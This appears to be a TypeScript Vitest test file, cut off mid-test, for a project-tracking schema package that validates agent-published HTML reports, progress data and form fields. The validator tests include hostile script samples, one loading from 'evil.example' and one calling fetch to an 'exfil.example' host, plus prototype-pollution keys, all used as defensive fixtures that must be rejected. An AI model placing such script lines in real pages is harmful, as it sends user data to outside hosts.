import { describe, expect, it } from 'vitest';
import {
  AttachedFileSchema,
  CreateItemCommentInputSchema,
  CreateProjectInputSchema,
  DocumentFieldValuesInputSchema,
  DocumentSchema,
  FrictionEventInputSchema,
  ListInboxInputSchema,
  MCP_TOOL_NAMES,
  PHAROS_EDITORIAL_BASE,
  PHAROS_FRAME_STYLE,
  PHAROS_FRAME_STYLE_LIGHT_ONLY,
  PROJECT_ICON_NAMES,
  ProjectIconSchema,
  PublishDocumentInputSchema,
  PublishDocumentMcpInputSchema,
  REPORT_CSP_HEADER,
  REPORT_CSP_META,
  RenameSectionInputSchema,
  ReorderSidebarInputSchema,
  UpdateDocumentFieldsInputSchema,
  UpdateProjectAppearanceInputSchema,
  UpdateProjectInputSchema,
  UpsertProgressInputSchema,
  WorkspaceDataSchema,
  buildReportCspHeader,
  buildReportLintHints,
  computeChangesSince,
  computeConnections,
  computeProjectFolders,
  computeProjectProgress,
  computeProjectTopics,
  computeSubprojectRollup,
  daysBetween,
  defaultProjectIconForCategory,
  compareDeploymentParity,
  extractReportReferences,
  isSafeDeploymentUrl,
  normalizeProjectDeployments,
  findNextDeadline,
  formatRequestBrief,
  inferFileLocationType,
  isUpdatedAfter,
  lintVisualReportHtml,
  normalizeVisualReportHtml,
  resolveProjectIcon,
  validateFileLocation,
  validateVisualReportHtml,
  resolveStageVersion,
  UpsertStageInputSchema,
  withPharosFrameStyle,
  type AttachedFile,
  type Item,
  type PharosDocument,
  type Project,
  type ReportRequest,
  type Stage,
} from './index.js';

describe('@pharos/schema', () => {
  it('computes blended progress accurately from stages and items', () => {
    const stages: Stage[] = [
      { id: 's1', projectId: 'p1', title: 'Prep', order: 0, status: 'done', summary: 'Done' },
      { id: 's2', projectId: 'p1', title: 'Build', order: 1, status: 'active', summary: 'Active' },
      { id: 's3', projectId: 'p1', title: 'File', order: 2, status: 'upcoming', summary: 'Next' },
    ];
    const items: Item[] = [
      {
        id: 'i1',
        projectId: 'p1',
        stageId: 's1',
        title: 'Bank Letters',
        kind: 'milestone',
        status: 'done',
        summary: 'Completed',
        outcomes: ['Signed letters archived'],
        dependsOnItemIds: [],
        relatedDocumentIds: [],
        evidenceFileIds: [],
        updatedAt: '2026-12-05',
      },
      {
        id: 'i2',
        projectId: 'p1',
        stageId: 's2',
        title: 'Wire Receipt',
        kind: 'blocker',
        status: 'blocked',
        dueDate: '2026-12-12',
        summary: 'Waiting on bank',
        outcomes: [],
        dependsOnItemIds: ['i1'],
        relatedDocumentIds: [],
        evidenceFileIds: [],
        updatedAt: '2026-12-06',
      },
    ];

    const summary = computeProjectProgress(stages, items);
    expect(summary.completedStages).toBe(1);
    expect(summary.totalStages).toBe(3);
    expect(summary.completedItems).toBe(1);
    expect(summary.totalItems).toBe(2);
    expect(summary.blockedCount).toBe(1);
    expect(summary.percent).toBe(49);
  });

  it('finds the nearest upcoming deadline across items and stages', () => {
    const stages: Stage[] = [
      {
        id: 's1',
        projectId: 'p1',
        title: 'Submission',
        order: 0,
        status: 'active',
        summary: 'Submit packet',
        targetDate: '2026-12-20',
      },
    ];
    const items: Item[] = [
      {
        id: 'i1',
        projectId: 'p1',
        title: 'Prior Filing',
        kind: 'deadline',
        status: 'done',
        dueDate: '2026-12-08',
        summary: 'Already finished',
        outcomes: [],
        dependsOnItemIds: [],
        relatedDocumentIds: [],
        evidenceFileIds: [],
        updatedAt: '2026-12-07',
      },
      {
        id: 'i2',
        projectId: 'p1',
        title: 'Attorney Review',
        kind: 'deadline',
        status: 'open',
        dueDate: '2026-12-11',
        summary: 'Send draft packet',
        outcomes: [],
        dependsOnItemIds: [],
        relatedDocumentIds: [],
        evidenceFileIds: [],
        updatedAt: '2026-12-07',
      },
    ];

    expect(daysBetween('2026-12-07', '2026-12-11')).toBe(4);
    const next = findNextDeadline(items, stages, '2026-12-07');
    expect(next).toEqual({
      title: 'Attorney Review',
      dueDate: '2026-12-11',
      daysUntil: 4,
      itemId: 'i2',
    });
  });

  it('aggregates folder counts from both documents and files', () => {
    const docs: PharosDocument[] = [
      {
        id: 'd1',
        projectId: 'p1',
        folder: 'Financials',
        title: 'Runway',
        kind: 'report',
        summary: 'Summary',
        takeaway: 'Takeaway',
        certainty: 'confirmed',
        html: '<div>ok</div>',
        sourceFileIds: [],
        qualityWarnings: [],
        pinned: true,
        updatedAt: '2026-12-07',
      },
    ];
    const files: AttachedFile[] = [
      {
        id: 'f1',
        projectId: 'p1',
        name: 'Bank-Q4.pdf',
        folder: 'Financials',
        fileType: 'pdf',
        sizeLabel: '1.2 MB',
        certainty: 'confirmed',
        updatedAt: '2026-12-06',
        summary: 'Statement',
        previewSections: [],
      },
      {
        id: 'f2',
        projectId: 'p1',
        name: 'Lease.pdf',
        folder: 'Legal',
        fileType: 'pdf',
        sizeLabel: '840 KB',
        certainty: 'confirmed',
        updatedAt: '2026-12-05',
        summary: 'Office lease',
        previewSections: [],
      },
    ];

    expect(computeProjectFolders(docs, files)).toEqual([
      { name: 'Financials', docCount: 1, fileCount: 1 },
      { name: 'Legal', docCount: 0, fileCount: 1 },
    ]);
  });

  it('formats an actionable copy-brief prompt for Ask for Report', () => {
    const project: Project = {
      id: 'p1',
      name: 'Studio Permit & Launch',
      slug: 'studio-permit-launch',
      category: 'Legal & Licensing',
      summary: 'Permit filing prep',
      goal: 'Submit complete licensing binder',
      status: 'on_track',
      accent: 'rose',
      currentStageId: 's2',
      isSample: false,
      updatedAt: '2026-12-07',
    };
    const request: ReportRequest = {
      id: 'req_1',
      projectId: 'p1',
      targetFolder: 'Financials',
      prompt: 'Trace each investment transfer from personal savings to the operating account.',
      kind: 'new_report',
      status: 'open',
      referenceFileIds: ['f1'],
      createdAt: '2026-12-07',
      updatedAt: '2026-12-07',
    };
    const files: AttachedFile[] = [
      {
        id: 'f1',
        projectId: 'p1',
        name: 'Wire-Receipt-Nov.pdf',
        folder: 'Financials',
        fileType: 'pdf',
        sizeLabel: '420 KB',
        certainty: 'confirmed',
        updatedAt: '2026-12-02',
        summary: 'Wire transfer',
        previewSections: [],
      },
    ];

    const brief = formatRequestBrief({ request, project, files });
    expect(brief).toContain('Studio Permit & Launch');
    expect(brief).toContain('Target folder: Financials');
    expect(brief).toContain('Wire-Receipt-Nov.pdf');
    expect(brief).toContain('HTML/CSS/SVG visual report');
    // The report kit is the base for every new report (no longer paused)
    expect(brief).not.toMatch(/paused|do not add that class/i);
    expect(brief).toContain('Swiss Base Kit');
    expect(brief).toContain('class="page pharos-editorial"');
  });

  it('validates complete workspace payloads', () => {
    const parsed = WorkspaceDataSchema.parse({
      projects: [],
      stages: [],
      items: [],
      documents: [],
      requests: [],
      decisions: [],
      files: [],
    });
    expect(parsed.projects).toEqual([]);
  });

  it('keeps readyScope optional and requires a full, nonblank identity only for claimable', () => {
    expect(ListInboxInputSchema.parse({})).toEqual({});
    expect(ListInboxInputSchema.parse({ readyScope: 'all' })).toEqual({ readyScope: 'all' });
    for (const forAgent of ['claude', 'owner', 'otopus:claude#7']) {
      expect(ListInboxInputSchema.parse({ forAgent })).toEqual({ forAgent });
      expect(
        ListInboxInputSchema.parse({ readyScope: 'claimable', forAgent: ` ${forAgent} ` }),
      ).toEqual({ readyScope: 'claimable', forAgent });
    }
    expect(
      ListInboxInputSchema.safeParse({ readyScope: 'mine', forAgent: 'claude' }).success,
    ).toBe(false);
  });

  it.each([undefined, '', '   '])('rejects claimable with forAgent=%j', (forAgent) => {
    const parsed = ListInboxInputSchema.safeParse({ readyScope: 'claimable', forAgent });
    expect(parsed.success).toBe(false);
    if (!parsed.success) {
      expect(parsed.error.issues).toContainEqual(
        expect.objectContaining({ path: ['forAgent'], message: expect.stringMatching(/claimable/) }),
      );
    }
  });

  it('locks MCP surface to exactly 8 charter tools', () => {
    expect(MCP_TOOL_NAMES).toEqual([
      'list_projects',
      'project_snapshot',
      'list_inbox',
      'upsert_progress',
      'publish_document',
      'attach_file',
      'ask_decision',
      'read_document',
    ]);
    expect(MCP_TOOL_NAMES).toHaveLength(8);
  });

  it('validates bespoke HTML/SVG visual reports and rejects raw Markdown or unsafe scripts', () => {
    expect(
      validateVisualReportHtml(
        '<!doctype html><html><head><style>body{font:14px sans-serif}</style></head><body><section><h1>Brief</h1><svg viewBox="0 0 10 10"></svg></section></body></html>',
      ),
    ).toEqual({ ok: true });

    const mdRes = validateVisualReportHtml('# Executive Summary\n\n- Bullet 1\n- Bullet 2');
    expect(mdRes.ok).toBe(false);

    const xssRes = validateVisualReportHtml(
      '<div><script src="https://evil.example/a.js"></script><iframe src="https://x.test"></iframe></div>',
    );
    expect(xssRes.ok).toBe(false);
    if (!xssRes.ok) {
      expect(xssRes.errors.length).toBeGreaterThanOrEqual(2);
    }

    const netRes = validateVisualReportHtml(
      '<div><script>fetch("https://exfil.example")</script></div>',
    );
    expect(netRes.ok).toBe(false);
  });

  it('normalizes partial HTML fragments with strict CSP meta and Pharos bridge idempotently', () => {
    const normalized = normalizeVisualReportHtml(
      '<section><h1>Q4 Cash</h1><button data-file-id="f1">Open</button></section>',
      'Q4 Cash',
    );
    expect(normalized).toContain('<!doctype html>');
    expect(normalized).toContain(REPORT_CSP_META);
    expect(normalized).toContain('pharos:open-file');
    expect(normalized).toContain('pharos:height');
    expect(normalized).toContain('pharos:theme');

    // Calling again is idempotent (does not duplicate the bridge script)
    const twice = normalizeVisualReportHtml(normalized, 'Q4 Cash');
    expect(twice.match(/data-pharos-bridge="1"/g)?.length).toBe(1);
  });

  it('lints visual reports with non-blocking warnings for prose walls and missing visuals (gap_14)', () => {
    const good = lintVisualReportHtml(
      '<html><body><div class="hero"><h1>Runway</h1><p>14.5 months left.</p></div><div class="kpi">14.5 mo</div><svg viewBox="0 0 10 10"></svg><button data-file-id="f1">Ledger</button></body></html>',
      { takeaway: '14.5 months runway remaining after Q4 close.', sourceFileIds: ['f1'] },
    );
    expect(good.warnings).toEqual([]);
    expect(good.metrics.hasSvg).toBe(true);
    expect(good.metrics.hasKpi).toBe(true);

    const proseOnly = lintVisualReportHtml(
      `<html><body><div>${'word '.repeat(120)}</div></body></html>`,
      { takeaway: 'Short', sourceFileIds: ['f1'] },
    );
    expect(proseOnly.warnings.length).toBeGreaterThanOrEqual(2);
    expect(proseOnly.warnings.some((w) => /No visual element/i.test(w))).toBe(true);
    expect(proseOnly.warnings.some((w) => /data-file-id/i.test(w))).toBe(true);
  });

  it('computes unseen changes since lastViewedAt cleanly (gap_07)', () => {
    expect(isUpdatedAfter('2026-12-08T12:00:00.000Z', '2026-12-08T10:00:00.000Z')).toBe(true);
    expect(isUpdatedAfter('2026-12-08T09:00:00.000Z', '2026-12-08T10:00:00.000Z')).toBe(false);

    const changes = computeChangesSince({
      lastViewedAt: '2026-12-08T10:00:00.000Z',
      documents: [
        {
          id: 'd1',
          projectId: 'p1',
          folder: 'Reports',
          title: 'Fresh Brief',
          kind: 'report',
          summary: 'S',
          takeaway: 'T',
          certainty: 'confirmed',
          html: '<svg></svg>',
          sourceFileIds: [],
          qualityWarnings: [],
          pinned: false,
          updatedAt: '2026-12-08T11:00:00.000Z',
        },
      ],
      items: [],
      decisions: [],
    });
    expect(changes.hasUnseen).toBe(true);
    expect(changes.totalChanges).toBe(1);
    expect(changes.updatedDocuments[0]?.id).toBe('d1');
  });

  it('validates task claim/release and trimmed comment inputs', () => {
    const parsed = UpsertProgressInputSchema.parse({
      project: { id: 'p1', name: 'Demo', summary: 'Summary' },
      items: [
        {
          id: 'i1',
          title: 'Task',
          kind: 'action',
          status: 'open',
          summary: 'Work',
          claim: { agent: '  claude  ' },
        },
      ],
      comments: [{ itemId: 'i1', author: '  claude ', body: '  Started work  ' }],
    });
    expect(parsed.items?.[0]?.claim?.agent).toBe('claude');
    expect(parsed.comments?.[0]).toEqual({
      itemId: 'i1',
      author: 'claude',
      body: 'Started work',
    });

    expect(
      CreateItemCommentInputSchema.parse({ body: '  Owner note  ', to: '  claude  ' }),
    ).toEqual({
      body: 'Owner note',
      to: 'claude',
    });
    expect(CreateItemCommentInputSchema.safeParse({ body: '   ' }).success).toBe(false);
    expect(CreateItemCommentInputSchema.safeParse({ body: 'a'.repeat(4001) }).success).toBe(false);

    // Document-targeted & addressed comment without resending project name/summary
    const docNote = UpsertProgressInputSchema.parse({
      project: { id: 'p1' },
      comments: [
        {
          documentId: 'doc_1',
          author: ' gemini ',
          to: ' claude ',
          body: '  Review notes on rules draft  ',
        },
      ],
      resolveComments: [{ commentId: 'cmt_1', resolvedBy: ' claude ' }],
    });
    expect(docNote.comments?.[0]).toEqual({
      documentId: 'doc_1',
      author: 'gemini',
      to: 'claude',
      body: 'Review notes on rules draft',
    });
    expect(docNote.resolveComments?.[0]).toEqual({ commentId: 'cmt_1', resolvedBy: 'claude' });

    // Must specify exactly one of itemId or documentId
    expect(
      UpsertProgressInputSchema.safeParse({
        project: { id: 'p1' },
        comments: [{ author: 'gemini', body: 'Missing target' }],
      }).success,
    ).toBe(false);
    expect(
      UpsertProgressInputSchema.safeParse({
        project: { id: 'p1' },
        comments: [{ itemId: 'i1', documentId: 'd1', author: 'gemini', body: 'Both targets' }],
      }).success,
    ).toBe(false);
  });

  it('adds the Pharos frame style once, after the report styles', () => {
    const html =
      '<!doctype html><html><head><style>body{background:#fff}</style></head><body>x</body></html>';
    const framed = withPharosFrameStyle(html);
    expect(framed.indexOf('data-pharos-frame')).toBeGreaterThan(framed.indexOf('#fff'));
    expect(framed.indexOf('data-pharos-frame')).toBeLessThan(framed.indexOf('</head>'));
    // A light-only report keeps its light page in dark mode, so its text stays readable.
    expect(framed).not.toContain('background:transparent!important');
    expect(framed).toContain('html.dark,html.dark body{background-color:#ffffff}');
    // Numbers like "06" never break inside: words wrap only when they cannot fit a line.
    expect(framed).not.toMatch(/h2[^}]*overflow-wrap:anywhere/);
    const darkAware =
      '<html><head><style>html.dark body{background:#111;color:#eee}</style></head><body>x</body></html>';
    expect(withPharosFrameStyle(darkAware)).toContain('background:transparent!important');
    expect(
      withPharosFrameStyle(
        '<style>@media (prefers-color-scheme: dark){body{color:#eee}}</style><p>x</p>',
      ),
    ).toContain('background:transparent!important');
    // The bridge script's own dark popover styles do not count as the report's dark mode.
    const bridged =
      '<html><head><style>body{color:#111}</style><script>s.textContent="html.dark .pharos-term-pop{}"</script></head><body>x</body></html>';
    expect(withPharosFrameStyle(bridged)).not.toContain('background:transparent!important');
    expect(withPharosFrameStyle(framed)).toBe(framed);
    expect(withPharosFrameStyle('<p>bare</p>')).toContain('data-pharos-frame');
  });

  it('treats date-only updatedAt stamps as the local start of that day when comparing to lastViewedAt', () => {
    const lateDayBeforeLocal = new Date(2026, 11, 7, 23, 59, 59, 999).toISOString();
    const startOfDayLocal = new Date(2026, 11, 8, 0, 0, 0, 0).toISOString();
    const morningLocal = new Date(2026, 11, 8, 9, 30, 0, 0).toISOString();
    const nextDayLocal = new Date(2026, 11, 9, 0, 0, 0, 0).toISOString();

    // Last visit before the day began: changed.
    expect(isUpdatedAfter('2026-12-08', lateDayBeforeLocal)).toBe(true);
    // Visit at the very start of that day or later in it: not changed.
    expect(isUpdatedAfter('2026-12-08', startOfDayLocal)).toBe(false);
    expect(isUpdatedAfter('2026-12-08', morningLocal)).toBe(false);
    expect(isUpdatedAfter('2026-12-08', nextDayLocal)).toBe(false);
    expect(isUpdatedAfter('2026-12-07', morningLocal)).toBe(false);
    // Full timestamps keep their exact time.
    expect(isUpdatedAfter(new Date(2026, 11, 8, 10, 0).toISOString(), morningLocal)).toBe(true);
    // A date-only visit (older data) counts as the end of that day.
    expect(isUpdatedAfter(new Date(2026, 11, 8, 10, 0).toISOString(), '2026-12-08')).toBe(false);
    expect(isUpdatedAfter('2026-12-08', '2026-12-08')).toBe(false);
    expect(isUpdatedAfter('2026-12-09', '2026-12-08')).toBe(true);

    const sampleItem: Item = {
      id: 'i_date_only',
      projectId: 'p1',
      title: 'Legacy dated task',
      kind: 'action',
      status: 'open',
      summary: 'Stamped with YYYY-MM-DD only',
      outcomes: [],
      dependsOnItemIds: [],
      relatedDocumentIds: [],
      evidenceFileIds: [],
      updatedAt: '2026-12-08',
    };

    const visitedDayBefore = computeChangesSince({
      lastViewedAt: lateDayBeforeLocal,
      documents: [],
      items: [sampleItem],
      decisions: [],
    });
    expect(visitedDayBefore.hasUnseen).toBe(true);
    expect(visitedDayBefore.updatedItems.map((i) => i.id)).toEqual(['i_date_only']);

    const visitedSameDay = computeChangesSince({
      lastViewedAt: morningLocal,
      documents: [],
      items: [sampleItem],
      decisions: [],
    });
    expect(visitedSameDay.hasUnseen).toBe(false);
    expect(visitedSameDay.updatedItems).toEqual([]);
  });

  it('validates project icons (supported lucide names or single emoji) and resolves category defaults', () => {
    expect(PROJECT_ICON_NAMES.length).toBeGreaterThanOrEqual(20);
    expect(ProjectIconSchema.safeParse('Scale').success).toBe(true);
    expect(ProjectIconSchema.safeParse('Rocket').success).toBe(true);
    expect(ProjectIconSchema.safeParse('🚀').success).toBe(true);
    expect(ProjectIconSchema.safeParse('⚖️').success).toBe(true);

    expect(ProjectIconSchema.safeParse('NotARealIcon').success).toBe(false);
    expect(ProjectIconSchema.safeParse('ab').success).toBe(false);
    expect(ProjectIconSchema.safeParse('🚀🚀').success).toBe(false);
    expect(ProjectIconSchema.safeParse('').success).toBe(false);

    expect(UpdateProjectAppearanceInputSchema.safeParse({ icon: 'Plane' }).success).toBe(true);
    expect(UpdateProjectAppearanceInputSchema.safeParse({ accent: 'teal' }).success).toBe(true);
    expect(UpdateProjectAppearanceInputSchema.safeParse({}).success).toBe(false);

    expect(defaultProjectIconForCategory('Legal')).toBe('Scale');
    expect(defaultProjectIconForCategory('Compliance')).toBe('FileCheck');
    expect(defaultProjectIconForCategory('Operations')).toBe('Briefcase');
    expect(defaultProjectIconForCategory('Strategy')).toBe('Rocket');
    expect(defaultProjectIconForCategory('Product')).toBe('Code');
    expect(defaultProjectIconForCategory('Personal')).toBe('Folder');

    expect(resolveProjectIcon({ category: 'Legal' })).toBe('Scale');
    expect(resolveProjectIcon({ category: 'Legal', icon: '🎯' })).toBe('🎯');
  });

  it('injects click-gated explain-term bridge with in-place popover, 80-character truncation, and section reporting', () => {
    const normalized = normalizeVisualReportHtml(
      '<section data-section="Overview"><h2>Overview</h2><span data-tip="Plain meaning" data-explain="Term">Term</span></section>',
      'Bridge Check',
    );
    expect(normalized).toContain('fromClick: true');
    expect(normalized).toContain('.slice(0, 80)');
    expect(normalized).toContain('pharos:sections');
    expect(normalized).toContain('[data-section]');
    expect(normalized).toContain('pharos-term-pop');
    // Pharos does not ask agents for reports: the popover has no ask button
    expect(normalized).not.toContain('Ask for deeper brief');
    expect(normalized).not.toContain("className = 'pharos-term-ask'");
    expect(normalized).toContain('wireTermAccessibility');
    expect(normalized).toContain('Escape');

    // Bridge builds popover strictly via textContent (never innerHTML)
    const bridgeMatch = normalized.match(
      /<script\b[^>]*data-pharos-bridge="1"[^>]*>([\s\S]*?)<\/script>/i,
    );
    expect(bridgeMatch?.[1]).toBeTruthy();
    expect(bridgeMatch?.[1]).not.toContain('innerHTML');

    // Upgrading an older stored report with an outdated bridge marker replaces it cleanly without duplicating
    const outdated =
      '<!doctype html><html><head></head><body><section data-section="One">Hi</section><script data-pharos-bridge="1">/* old */</script></body></html>';
    const upgraded = normalizeVisualReportHtml(outdated, 'Upgraded');
    expect(upgraded).toContain('pharos:sections');
    expect(upgraded).toContain('pharos-term-pop');
    expect(upgraded.match(/data-pharos-bridge="1"/g)?.length).toBe(1);

    // Runtime check: interactive form controls / links / plain buttons with data-tip must NOT be hijacked,
    // while glossary spans open an in-place popover and post explain-term only when clicking its Ask button.
    const posted: unknown[] = [];
    const docListeners: Record<string, Array<(ev: unknown) => void>> = {};
    type FakeEl = {
      tagName: string;
      attrs: Record<string, string>;
      className: string;
      classes: Set<string>;
      classList: {
        add: (c: string) => void;
        remove: (c: string) => void;
        toggle: (c: string, force?: boolean) => void;
      };
      style: Record<string, string>;
      textContent: string;
      type?: string;
      parentNode: FakeEl | null;
      children: FakeEl[];
      listeners: Record<string, Array<(ev: unknown) => void>>;
      focused: boolean;
      offsetWidth: number;
      offsetHeight: number;
      scrollHeight: number;
      clientWidth: number;
      getAttribute: (k: string) => string | null;
      setAttribute: (k: string, v: string) => void;
      hasAttribute: (k: string) => boolean;
      appendChild: (c: FakeEl) => FakeEl;
      removeChild: (c: FakeEl) => FakeEl;
      contains: (n: FakeEl | null) => boolean;
      addEventListener: (t: string, fn: (ev: unknown) => void) => void;
      closest: (sel: string) => FakeEl | null;
      getBoundingClientRect: () => { left: number; top: number; bottom: number; right: number };
      focus: () => void;
    };

    const matchesSingle = (el: FakeEl, raw: string): boolean => {
      const s = raw.trim();
      if (s === '[data-file-id]') return el.hasAttribute('data-file-id');
      if (s === '[data-tip]') return el.hasAttribute('data-tip');
      if (s === '[data-explain]') return el.hasAttribute('data-explain');
      if (s === 'a[href]') return el.tagName === 'A' && el.hasAttribute('href');
      if (['button', 'input', 'select', 'textarea', 'label', 'summary', 'option'].includes(s)) {
        return el.tagName === s.toUpperCase();
      }
      return false;
    };

    const makeEl = (tag: string, attrs: Record<string, string> = {}, text = ''): FakeEl => {
      const classes = new Set<string>();
      const el: FakeEl = {
        tagName: tag.toUpperCase(),
        attrs: { ...attrs },
        className: '',
        classes,
        classList: {
          add: (c) => classes.add(c),
          remove: (c) => classes.delete(c),
          toggle: (c, force) => {
            if (force === undefined ? !classes.has(c) : force) classes.add(c);
            else classes.delete(c);
          },
        },
        style: {},
        textContent: text,
        parentNode: null,
        children: [],
        listeners: {},
        focused: false,
        offsetWidth: 280,
        offsetHeight: 110,
        scrollHeight: 600,
        clientWidth: 800,
        getAttribute: (k) => (k in el.attrs ? el.attrs[k]! : null),
        setAttribute: (k, v) => {
          el.attrs[k] = v;
        },
        hasAttribute: (k) => k in el.attrs,
        appendChild: (c) => {
          c.parentNode = el;
          el.children.push(c);
          return c;
        },
        removeChild: (c) => {
          el.children = el.children.filter((x) => x !== c);
          c.parentNode = null;
          return c;
        },
        contains: (n) => {
          let cur = n;
          while (cur) {
            if (cur === el) return true;
            cur = cur.parentNode;
          }
          return false;
        },
        addEventListener: (t, fn) => {
          (el.listeners[t] ??= []).push(fn);
        },
        closest: (sel) => {
          const parts = sel.split(',');
          let cur: FakeEl | null = el;
          while (cur) {
            if (parts.some((p) => matchesSingle(cur!, p))) return cur;
            cur = cur.parentNode;
          }
          return null;
        },
        getBoundingClientRect: () => ({ left: 40, top: 100, bottom: 120, right: 160 }),
        focus: () => {
          el.focused = true;
        },
      };
      return el;
    };

    const body = makeEl('body');
    const head = makeEl('head');
    const docEl = makeEl('html');
    const labelWithTip = makeEl('label', { 'data-tip': 'Scaled architectural drawing' });
    const checkbox = makeEl('input', { type: 'checkbox', 'data-field': 'site_plan_done' });
    labelWithTip.appendChild(checkbox);
    const plainBtnWithTip = makeEl('button', { 'data-tip': 'Saves the form' }, 'Save');
    const explainBtn = makeEl(
      'button',
      { 'data-tip': 'Explained button tip', 'data-explain': 'Escrow Cap' },
      'Escrow Cap',
    );
    const linkWithTip = makeEl('a', { href: '#s1', 'data-tip': 'Jump to section' }, 'Jump');
    const tdWithTip = makeEl('td', { 'data-tip': 'Table cell tip' }, 'Cell');
    const glossarySpan = makeEl(
      'span',
      { 'data-tip': 'Your share of building bills', 'data-explain': 'Pro-Rata Share' },
      'Pro-Rata Share',
    );
    const bareExplain = makeEl('span', { 'data-explain': 'Bare Term' }, 'Bare Term');
    for (const n of [
      labelWithTip,
      plainBtnWithTip,
      explainBtn,
      linkWithTip,
      tdWithTip,
      glossarySpan,
      bareExplain,
    ]) {
      body.appendChild(n);
    }

    const pendingTimers: Array<() => void> = [];
    const fakeDoc = {
      body,
      head,
      documentElement: docEl,
      readyState: 'complete',
      activeElement: body,
      createElement: (tag: string) => makeEl(tag),
      addEventListener: (t: string, fn: (ev: unknown) => void) => {
        (docListeners[t] ??= []).push(fn);
      },
      querySelectorAll: (sel: string) => {
        if (sel === '[data-tip],[data-explain]') {
          return [
            labelWithTip,
            plainBtnWithTip,
            explainBtn,
            linkWithTip,
            tdWithTip,
            glossarySpan,
            bareExplain,
          ];
        }
        return [];
      },
    };
    const fakeWin = {
      innerWidth: 800,
      scrollX: 0,
      scrollY: 0,
      parent: { postMessage: (msg: unknown) => posted.push(msg) },
      addEventListener: () => {},
    };

    new Function('window', 'document', 'setTimeout', 'clearTimeout', bridgeMatch![1]!)(
      fakeWin,
      fakeDoc,
      (fn: () => void, ms?: number) => {
        if (ms === 0) pendingTimers.push(fn);
        return 0;
      },
      () => {},
    );

    const dispatchClick = (target: FakeEl) => {
      let prevented = false;
      const ev = {
        target,
        isTrusted: true,
        defaultPrevented: false,
        preventDefault: () => {
          prevented = true;
          ev.defaultPrevented = true;
        },
        stopPropagation: () => {},
      };
      for (const fn of docListeners['click'] ?? []) fn(ev);
      return prevented;
    };

    // wireTermAccessibility skips native controls and avoids role="button" on TD cells
    expect(labelWithTip.hasAttribute('tabindex')).toBe(false);
    expect(plainBtnWithTip.hasAttribute('tabindex')).toBe(false);
    expect(tdWithTip.hasAttribute('role')).toBe(false);
    expect(glossarySpan.getAttribute('tabindex')).toBe('0');
    expect(glossarySpan.getAttribute('role')).toBe('button');

    // Clicking checkbox inside <label data-tip>, the label itself, button with data-tip, or link does NOT hijack click
    expect(dispatchClick(checkbox)).toBe(false);
    expect(dispatchClick(labelWithTip)).toBe(false);
    expect(dispatchClick(plainBtnWithTip)).toBe(false);
    expect(dispatchClick(linkWithTip)).toBe(false);
    expect(body.children.some((c) => c.className === 'pharos-term-pop')).toBe(false);

    // Clicking glossary span opens in-place popover without immediately firing pharos:explain-term
    const explainBefore = posted.filter(
      (m) => (m as { type?: string }).type === 'pharos:explain-term',
    ).length;
    expect(dispatchClick(glossarySpan)).toBe(true);
    const pop = body.children.find((c) => c.className === 'pharos-term-pop');
    expect(pop).toBeTruthy();
    expect(
      posted.filter((m) => (m as { type?: string }).type === 'pharos:explain-term').length,
    ).toBe(explainBefore);

    // The popover shows the explanation only: no ask button inside it
    const findByClass = (root: FakeEl, cls: string): FakeEl | undefined => {
      if (root.className === cls) return root;
      for (const c of root.children) {
        const hit = findByClass(c, cls);
        if (hit) return hit;
      }
      return undefined;
    };
    expect(findByClass(pop!, 'pharos-term-body')).toBeTruthy();
    expect(findByClass(pop!, 'pharos-term-ask')).toBeUndefined();
    expect(findByClass(pop!, 'pharos-term-foot')).toBeUndefined();
    // Closing it by clicking the term again
    expect(dispatchClick(glossarySpan)).toBe(true);
    if (body.children.some((c) => c.className === 'pharos-term-pop')) {
      for (const fn of docListeners['keydown'] ?? [])
        fn({ key: 'Escape', preventDefault: () => {} });
    }
    expect(body.children.some((c) => c.className === 'pharos-term-pop')).toBe(false);

    // Escape closes an open popover and restores focus to anchor
    glossarySpan.focused = false;
    expect(dispatchClick(glossarySpan)).toBe(true);
    expect(body.children.some((c) => c.className === 'pharos-term-pop')).toBe(true);
    for (const fn of docListeners['keydown'] ?? []) {
      fn({ key: 'Escape', isTrusted: true, preventDefault: () => {} });
    }
    expect(body.children.some((c) => c.className === 'pharos-term-pop')).toBe(false);
    expect(glossarySpan.focused).toBe(true);

    // A click on any term never sends a request to Pharos: not with a popover, not bare
    expect(dispatchClick(bareExplain)).toBe(true);
    expect(posted.some((m) => (m as { type?: string }).type === 'pharos:explain-term')).toBe(false);

    // Explicit <button data-explain data-tip> opens the popover, and focusout closes it when focus leaves
    expect(dispatchClick(explainBtn)).toBe(true);
    const btnPop = body.children.find((c) => c.className === 'pharos-term-pop')!;
    expect(btnPop).toBeTruthy();
    fakeDoc.activeElement = body;
    for (const fn of btnPop.listeners['focusout'] ?? []) fn({});
    while (pendingTimers.length > 0) pendingTimers.shift()!();
    expect(body.children.some((c) => c.className === 'pharos-term-pop')).toBe(false);
  });

  it('validates report form field keys, types, string lengths, and key count limits and injects fields bridge', () => {
    expect(
      DocumentFieldValuesInputSchema.safeParse({
        site_plan_done: true,
        'site-plan_note-1': 'Sheet A1',
        a: '',
      }).success,
    ).toBe(true);

    expect(UpdateDocumentFieldsInputSchema.safeParse({ values: { ok_key: false } }).success).toBe(
      true,
    );
    expect(
      PublishDocumentInputSchema.safeParse({
        projectId: 'p1',
        folder: 'Checklists',
        title: 'Permit Checklist',
        summary: 'Summary',
        takeaway: 'Takeaway line here',
        html: '<div><input data-field="done" type="checkbox" /></div>',
        fieldValues: { done: false, note: 'Initial' },
        agent: '  claude  ',
      }).success,
    ).toBe(true);

    // Bad keys rejected (and __proto__ is never retained)
    expect(DocumentFieldValuesInputSchema.safeParse({ 'bad key': 'x' }).success).toBe(false);
    expect(DocumentFieldValuesInputSchema.safeParse({ 'bad.key': 'x' }).success).toBe(false);
    expect(DocumentFieldValuesInputSchema.safeParse({ '': 'x' }).success).toBe(false);
    expect(DocumentFieldValuesInputSchema.safeParse({ ['k'.repeat(65)]: 'x' }).success).toBe(false);
    expect(DocumentFieldValuesInputSchema.safeParse({ constructor: 'x' }).success).toBe(false);
    expect(DocumentFieldValuesInputSchema.safeParse({ prototype: 'x' }).success).toBe(false);
    const protoParsed = DocumentFieldValuesInputSchema.safeParse(JSON.parse('{"__proto__":"x"}'));
    if (protoParsed.success) {
      expect(Object.keys(protoParsed.data)).toEqual([]);
    }

    // Oversize string (> 4000 chars) and unsupported value types rejected
    expect(DocumentFieldValuesInputSchema.safeParse({ k: 'a'.repeat(4000) }).success).toBe(true);
    expect(DocumentFieldValuesInputSchema.safeParse({ k: 'a'.repeat(4001) }).success).toBe(false);
    expect(DocumentFieldValuesInputSchema.safeParse({ k: 42 }).success).toBe(false);
